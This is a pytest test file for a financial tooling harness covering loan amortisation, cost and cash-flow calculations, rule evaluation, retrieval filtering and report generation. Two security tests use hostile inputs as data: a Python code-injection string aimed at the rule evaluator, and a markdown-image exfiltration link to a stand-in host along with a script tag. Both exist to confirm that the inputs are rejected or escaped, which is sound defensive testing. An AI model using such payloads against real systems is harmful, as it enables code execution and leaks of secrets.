import hashlib
import json
from pathlib import Path
from decimal import Decimal

import pytest

from engineering_harness.errors import ToolError
from engineering_harness.protocol import AssetInput, ToolContext
from engineering_harness.tools.domain import HANDLERS, evaluate_rule


def context(inputs=None, params=None, knowledge=None, environment="demo"):
    assets = {}
    for role, value in (inputs or {}).items():
        raw = json.dumps(value).encode()
        assets[role] = AssetInput("asset-" + role, role, hashlib.sha256(raw).hexdigest(), "application/json", raw)
    return ToolContext("t1", "p1", "b1", "r1", "i1", "a1", environment, Path("/tmp"), assets, params or {}, knowledge=knowledge or [])


def run(name, inputs, params=None):
    result = HANDLERS[name](context(inputs, params))
    return result.outputs[0].data


def terms(**updates):
    return dict(principal="120000", annual_rate="0.12", term_months=12,
                principal_grace_months=2, repayment_method="EQUAL_PRINCIPAL",
                interest_convention="NOMINAL_MONTHLY", currency="CNY", **updates)


def schedule_input(overrides=None):
    loan = terms()
    loan.update(overrides or {})
    return {"loan_terms": loan, "drawdown_plan": {"drawdowns": [{"month": 0, "amount": loan["principal"]}]}}


def cost_input():
    return {"bom": {"items": [{"id": "robot", "quantity": "2", "unit": "ea"}]},
            "quotes": {"items": [{"id": "q1", "bom_item_id": "robot", "unit": "ea", "unit_price": "60000", "tax_rate": "0", "price_basis": "NET", "currency": "CNY", "valid_from": "2026-01-01", "valid_to": "2026-12-31", "scope_codes": ["hardware"]}]},
            "cost_parameters": {"currency": "CNY", "as_of": "2026-10-24", "tax_policy": {"recoverable": False}, "items": [{"id": "equipment", "pricing_method": "QUANTITY_UNIT_PRICE", "bom_item_id": "robot", "quote_id": "q1"}]}}


def cash_input():
    return {"cost_result": {"currency": "CNY", "complete": True, "total_investment": "120000"},
            "operating_baseline": {"currency": "CNY", "monthly": [{"month": i, "baseline_operating_cash": "0", "proposed_operating_cash": "12000" if i else "0"} for i in range(13)]},
            "business_assumptions": {"annual_discount_rate": "0", "benefit_scopes": [], "monthly": [{"month": i, "capex": "120000" if not i else "0", "delta_nwc": "0", "tax": "0", "other_cash": "0", "residual": "0"} for i in range(13)]}}


def test_loan_reference_grace_included_and_conservation():
    result = run("loan.schedule", schedule_input())
    assert result["totals"]["interest"] == "9000.00"
    assert result["totals"]["principal"] == "120000.00"
    assert len(result["monthly"]) == 13
    assert result["monthly"][2]["principal"] == "0.00"
    assert result["monthly"][3]["principal"] == "12000.00"
    assert result["monthly"][-1]["closing_balance"] == "0.00"


@pytest.mark.parametrize("method", ["ANNUITY", "EQUAL_PRINCIPAL"])
def test_zero_rate_rounding_tail_conserves_principal(method):
    result = run("loan.schedule", schedule_input({"principal": "100", "annual_rate": "0", "term_months": 3, "principal_grace_months": 0, "repayment_method": method}))
    assert [row["principal"] for row in result["monthly"][1:]] == ["33.33", "33.33", "33.34"]
    assert result["totals"]["interest"] == "0.00"


def test_annuity_known_payment_and_tail():
    result = run("loan.schedule", schedule_input({"principal": "100000", "annual_rate": "0.12", "principal_grace_months": 0, "repayment_method": "ANNUITY"}))
    assert result["monthly"][1]["debt_service"] == "8884.88"
    assert result["totals"]["principal"] == "100000.00"


def test_fee_not_lost_and_not_hidden_in_interest():
    data = schedule_input()
    data["fee_schedule"] = {"currency": "CNY", "fees": [{"month": 0, "amount": "1000"}, {"month": 12, "amount": "100"}]}
    result = run("loan.schedule", data)
    assert result["totals"]["total_cash_paid"] == "130100.00"
    assert result["totals"]["interest"] == "9000.00"


@pytest.mark.parametrize("overrides", [{"annual_rate": 0.12}, {"annual_rate": None}, {"annual_rate": "NaN"}, {"interest_convention": "ACT_365"}, {"principal_grace_months": 12}, {"rate_type": "VARIABLE"}, {"capitalize_interest": True}])
def test_loan_rejects_unknown_or_unsupported_terms(overrides):
    with pytest.raises(ToolError):
        run("loan.schedule", schedule_input(overrides))


def test_parse_json_citation_pointer_and_csv_cells():
    result = run("documents.parse", {"source": {"a/b": [42]}})
    assert result["segments"][0]["citation"]["locator"] == "/a~1b/0"
    ctx = context()
    ctx.inputs["source"] = AssetInput("s", "source", "abc", "text/csv", b'a,"b,c"\n1,2\n')
    parsed = HANDLERS["documents.parse"](ctx).outputs[0].data
    assert parsed["segments"][1]["text"] == "b,c"
    assert parsed["segments"][1]["citation"]["locator"] == "row:1;column:2"


def test_unsupported_pdf_is_not_fabricated_as_text():
    ctx = context()
    ctx.inputs["source"] = AssetInput("s", "source", "abc", "application/pdf", b"%PDF fake")
    with pytest.raises(ToolError, match="No PDF"):
        HANDLERS["documents.parse"](ctx)


def test_cost_exact_decimal_and_net_tax():
    data = cost_input()
    data["quotes"]["items"][0].update(unit_price="0.10", tax_rate="0")
    data["cost_parameters"]["items"].append({"id": "install", "pricing_method": "LUMP_SUM", "amount": "0.20", "tax_rate": "0", "price_basis": "NET", "entity_id": "site", "scope_codes": ["install"]})
    result = run("cost.calculate", data)
    assert result["total_investment"] == "0.40"


def test_cost_tax_inclusive_and_recovery():
    data = cost_input()
    data["bom"]["items"][0]["quantity"] = "1"
    data["quotes"]["items"][0].update(unit_price="113.00", tax_rate="0.13", price_basis="GROSS")
    data["cost_parameters"]["tax_policy"]["recoverable"] = True
    result = run("cost.calculate", data)
    assert result["known_subtotal"] == {"net": "100.00", "tax": "13.00", "gross": "113.00", "investment": "100.00"}


def test_cost_summary_counted_once_and_rate_base():
    data = cost_input()
    data["cost_parameters"]["items"][0]["parent_id"] = "total"
    data["cost_parameters"]["items"] += [{"id": "total", "pricing_method": "SUMMARY"}, {"id": "design", "parent_id": "total", "pricing_method": "RATE_ON_BASE", "base_item_ids": ["equipment"], "rate": "0.10", "tax_rate": "0", "entity_id": "project", "scope_codes": ["design"]}]
    assert run("cost.calculate", data)["total_investment"] == "132000.00"


def test_missing_quote_returns_partial_not_zero_total():
    data = cost_input()
    data["quotes"]["items"] = []
    result = run("cost.calculate", data)
    assert result["total_investment"] is None
    assert result["complete"] is False
    assert result["missing_fields"]


def test_expired_quote_not_in_total():
    data = cost_input()
    data["quotes"]["items"][0]["valid_to"] = "2025-12-31"
    result = run("cost.calculate", data)
    assert result["total_investment"] is None
    assert result["known_subtotal"]["gross"] == "0.00"


def test_cost_scope_overlap_rejected():
    data = cost_input()
    data["cost_parameters"]["items"].append({"id": "duplicate", "pricing_method": "LUMP_SUM", "amount": "100", "tax_rate": "0", "price_basis": "NET", "entity_id": "robot", "scope_codes": ["hardware"]})
    with pytest.raises(ToolError) as error:
        run("cost.calculate", data)
    assert error.value.code == "COST_SCOPE_DUPLICATED"


def test_cost_cycle_rejected():
    data = cost_input()
    data["cost_parameters"]["items"] = [{"id": "a", "parent_id": "b", "pricing_method": "SUMMARY"}, {"id": "b", "parent_id": "a", "pricing_method": "SUMMARY"}]
    with pytest.raises(ToolError) as error:
        run("cost.calculate", data)
    assert error.value.code == "COST_DEPENDENCY_CYCLE"


def test_cashflow_npv_payback_and_funding_gap():
    result = run("cashflow.calculate", cash_input())
    assert result["npv"]["project_fcf"] == "24000.00"
    assert result["payback"]["project_fcf"]["months"] == "10.0000"
    assert result["funding_gap"]["project"] == "120000.00"


def test_discount_is_effective_annual_not_annual_over_twelve():
    data = cash_input()
    for row in data["operating_baseline"]["monthly"]:
        row["proposed_operating_cash"] = "132000" if row["month"] == 12 else "0"
    data["business_assumptions"]["annual_discount_rate"] = "0.10"
    assert run("cashflow.calculate", data)["npv"]["project_fcf"] == "0.00"


def test_cashflow_integrates_debt_without_double_counting_project():
    data = cash_input()
    data["debt_schedule"] = run("loan.schedule", schedule_input())
    data["cfads_policy"] = {"scope": "PROJECT_INCREMENTAL", "id": "demo-cfads"}
    for event in data["business_assumptions"]["monthly"]:
        event["cfads"] = "12000" if event["month"] else "0"
    result = run("cashflow.calculate", data)
    assert result["npv"]["project_fcf"] == "24000.00"
    assert result["npv"]["equity_fcf"] == "15000.00"
    assert result["monthly"][0]["dscr"] is None
    assert result["monthly"][0]["dscr_status"] == "NO_DEBT_SERVICE"
    assert result["minimum_dscr"] == "0.9091"


def test_capex_and_benefit_overlap_errors():
    data = cash_input()
    data["cost_result"]["total_investment"] = "1"
    with pytest.raises(ToolError) as error:
        run("cashflow.calculate", data)
    assert error.value.code == "CAPEX_RECONCILIATION_FAILED"
    data = cash_input()
    data["business_assumptions"]["benefit_scopes"] = [{"entity_id": "line", "cost_code": "labor"}] * 2
    with pytest.raises(ToolError) as error:
        run("cashflow.calculate", data)
    assert error.value.code == "BENEFIT_SCOPE_DUPLICATED"


def test_tri_state_boolean_rules_and_missing_evidence():
    passed = {"op": "GE", "field": "borrower.revenue", "value": "100", "source_ref": "doc:1"}
    unknown = {"op": "EXISTS", "field": "borrower.collateral", "source_ref": "doc:2"}
    failed = {"op": "EQ", "field": "borrower.region", "value": "SH", "source_ref": "doc:3"}
    data = {"borrower": {"revenue": "200", "region": "BJ"}}
    assert evaluate_rule({"op": "AND", "args": [passed, unknown]}, data)[0] == "UNKNOWN"
    assert evaluate_rule({"op": "AND", "args": [failed, unknown]}, data)[0] == "FAIL"
    assert evaluate_rule({"op": "OR", "args": [passed, unknown]}, data)[0] == "PASS"
    assert evaluate_rule({"op": "OR", "args": [failed, unknown]}, data)[0] == "UNKNOWN"
    passed.pop("source_ref")
    assert evaluate_rule(passed, data)[0] == "UNKNOWN"


def test_dsl_never_evaluates_code():
    with pytest.raises(ToolError) as error:
        evaluate_rule({"op": "__import__('os').system('touch /tmp/pwn')"}, {})
    assert error.value.code == "INVALID_RULE"


def test_retrieval_rejects_cross_tenant_expired_and_unverified():
    base = dict(source_artifact_id="a1", sha256="abc", locator="line:1", text="码垛贷款 robot palletizing", verification_status="VERIFIED", effective_from="2026-01-01", effective_to="2026-12-31", tenant_id="t1", project_id="p1")
    records = [base, dict(base, source_artifact_id="a2", tenant_id="t2"), dict(base, source_artifact_id="a3", effective_to="2025-01-01"), dict(base, source_artifact_id="a4", verification_status="UNVERIFIED")]
    result = HANDLERS["knowledge.retrieve"](context(params={"query": "码垛 robot", "as_of": "2026-10-24T00:00:00Z", "max_items": 10}, knowledge=records)).outputs[0].data
    assert [item["citation"]["artifact_id"] for item in result["evidence"]] == ["a1"]


def test_report_hash_and_untrusted_content_escaped():
    ctx = context({"publication_manifest": {"title": "Example", "sections": [{"title": "Data", "content": "![leak](https://evil.test/?secret=x)<script>alert(1)</script>", "source_refs": [{"artifact_id": "a", "sha256": "abc", "locator": "/value"}]}]}}, {"template_version": "v1", "audience": "bank"})
    result = HANDLERS["report.build"](ctx)
    text = result.outputs[0].data
    assert "![leak](" not in text
    assert "<script>" not in text
    assert result.outputs[1].data["report_sha256"] == hashlib.sha256(text.encode()).hexdigest()
    assert result.outputs[1].data["published"] is False


def test_survey_missing_is_unknown_not_pass():
    result = HANDLERS["survey.validate"](context({"survey": {}}))
    assert result.outputs[0].data["validation_status"] == "UNKNOWN"
    assert result.missing_fields


def test_loan_match_valid_expired_unknown_and_demo_isolation():
    product = {"id": "valid", "bank_ref": "bank", "status": "ACTIVE", "verification_status": "VERIFIED",
               "effective_from": "2026-01-01", "effective_to": "2026-12-31", "required_documents": [],
               "eligibility_rule": {"op": "LE", "field": "funding.amount", "value": "200000", "source_ref": "doc1"}}
    inputs = {"borrower_profile": {"borrower_id": "borrower"}, "funding_need": {"amount": "120000"},
              "product_snapshot": {"products": [product, dict(product, id="expired", effective_to="2025-01-01"),
                                   dict(product, id="unknown", verification_status="UNVERIFIED"), dict(product, id="demo", demo_only=True)]}}
    result = HANDLERS["loan.match"](context(inputs, {"as_of": "2026-10-24T00:00:00Z"}, environment="production")).outputs[0].data
    assert {p["product_id"]: p["status"] for p in result["candidates"]} == {"valid": "PASS", "expired": "FAIL", "unknown": "UNKNOWN", "demo": "FAIL"}
    assert result["bank_approval"] is False


def test_application_missing_authorization_and_material_is_draft():
    inputs = {"borrower_profile": {"borrower_id": "borrower", "documents": []},
              "loan_match_result": {"candidates": [{"product_id": "product", "bank_ref": "bank", "status": "PASS", "required_documents": ["business_license"]}]},
              "approved_plan": {"borrower_id": "borrower", "status": "APPROVED", "approval_ref": "review-id"}}
    result = run("application.prepare", inputs, {"recipient_bank_ref": "bank"})
    assert result["status"] == "DRAFT"
    assert result["submitted"] is False
    assert {m["field"] for m in result["missing_fields"]} == {"customer_authorization", "documents.business_license"}
    inputs["customer_authorization"] = {"borrower_id": "other", "recipient_bank_ref": "bank"}
    with pytest.raises(ToolError) as error:
        run("application.prepare", inputs, {"recipient_bank_ref": "bank"})
    assert error.value.code == "AUTHORIZATION_SCOPE_MISMATCH"


def test_knowledge_restricted_snippet_does_not_downgrade_output():
    record = dict(source_artifact_id="a1", sha256="abc", locator="line:1", text="码垛贷款", verification_status="VERIFIED", effective_from="2026-01-01", effective_to="2026-12-31", classification="RESTRICTED")
    result = HANDLERS["knowledge.retrieve"](context(params={"query": "码垛", "as_of": "2026-10-24T00:00:00Z", "max_items": 1}, knowledge=[record]))
    assert result.outputs[0].classification == "RESTRICTED"


def test_documented_fixture_executes_all_nine_tools():
    fixture = json.loads((Path(__file__).parents[1] / "fixtures" / "domain-demo.json").read_text())
    seen = set()
    for step in fixture["steps"]:
        result = HANDLERS[step["tool"]](context(step["inputs"], step["params"], step.get("knowledge_records")))
        assert [asset.role for asset in result.outputs] == step["expected_output_roles"]
        seen.add(step["tool"])
    assert seen == set(HANDLERS)
